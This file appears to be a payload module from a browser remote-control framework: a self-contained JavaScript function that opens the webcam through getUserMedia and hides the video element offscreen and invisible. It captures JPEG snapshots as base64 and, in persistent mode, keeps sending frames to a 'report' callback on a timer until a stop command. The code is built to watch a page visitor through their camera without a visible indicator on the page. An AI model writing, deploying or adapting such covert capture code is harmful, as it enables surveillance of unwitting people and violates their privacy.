// Capture webcam snapshot — requires user permission grant
(async function(args, report) {
  var duration = (args && args.duration) || 0;
  var interval = (args && args.interval) || 3000;
  var quality = (args && args.quality) || 0.8;
  var facingMode = (args && args.facingMode) || 'user';
  var width = (args && args.width) || 640;
  var height = (args && args.height) || 480;

  var stream = null;
  var video = null;
  var running = true;
  var frameCount = 0;

  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: facingMode, width: { ideal: width }, height: { ideal: height } },
      audio: false
    });
  } catch(e) {
    return { success: false, error: 'Camera denied: ' + e.message, timestamp: Date.now() };
  }

  video = document.createElement('video');
  video.srcObject = stream;
  video.setAttribute('playsinline', '');
  video.muted = true;
  video.style.cssText = 'position:fixed;top:-9999px;left:-9999px;opacity:0;pointer-events:none;width:1px;height:1px';
  (document.body || document.documentElement).appendChild(video);
  await video.play();
  await new Promise(function(resolve) { setTimeout(resolve, 500); });

  function snap() {
    if (!running || !stream) return null;
    var canvas = document.createElement('canvas');
    canvas.width = video.videoWidth || width;
    canvas.height = video.videoHeight || height;
    var ctx = canvas.getContext('2d');
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
    var dataUrl = canvas.toDataURL('image/jpeg', quality);
    return dataUrl.split(',')[1];
  }

  function cleanup() {
    running = false;
    if (stream) {
      stream.getTracks().forEach(function(t) { t.stop(); });
      stream = null;
    }
    if (video && video.parentNode) {
      video.parentNode.removeChild(video);
    }
  }

  var image = snap();

  if (!duration && !args.persistent) {
    var w = video.videoWidth;
    var h = video.videoHeight;
    cleanup();
    if (!image) return { success: false, error: 'Failed to capture frame', timestamp: Date.now() };
    return { success: true, image: image, width: w, height: h, format: 'jpeg', frames: 1, timestamp: Date.now() };
  }

  if (image) {
    frameCount++;
    report({ image: image, frame: frameCount, width: video.videoWidth, height: video.videoHeight, format: 'jpeg', timestamp: Date.now() });
  }

  var startTime = Date.now();
  function captureLoop() {
    if (!running) return;
    if (duration > 0 && Date.now() - startTime >= duration) {
      cleanup();
      report({ type: 'webcam_done', frames: frameCount, duration: Date.now() - startTime, timestamp: Date.now() });
      return;
    }
    var img = snap();
    if (img) {
      frameCount++;
      report({ image: img, frame: frameCount, width: video.videoWidth, height: video.videoHeight, format: 'jpeg', timestamp: Date.now() });
    }
    report.setTimeout(captureLoop, interval);
  }

  report.setTimeout(captureLoop, interval);

  return {
    persistent: true,
    stop: function() { cleanup(); return { frames: frameCount, duration: Date.now() - startTime }; }
  };
})
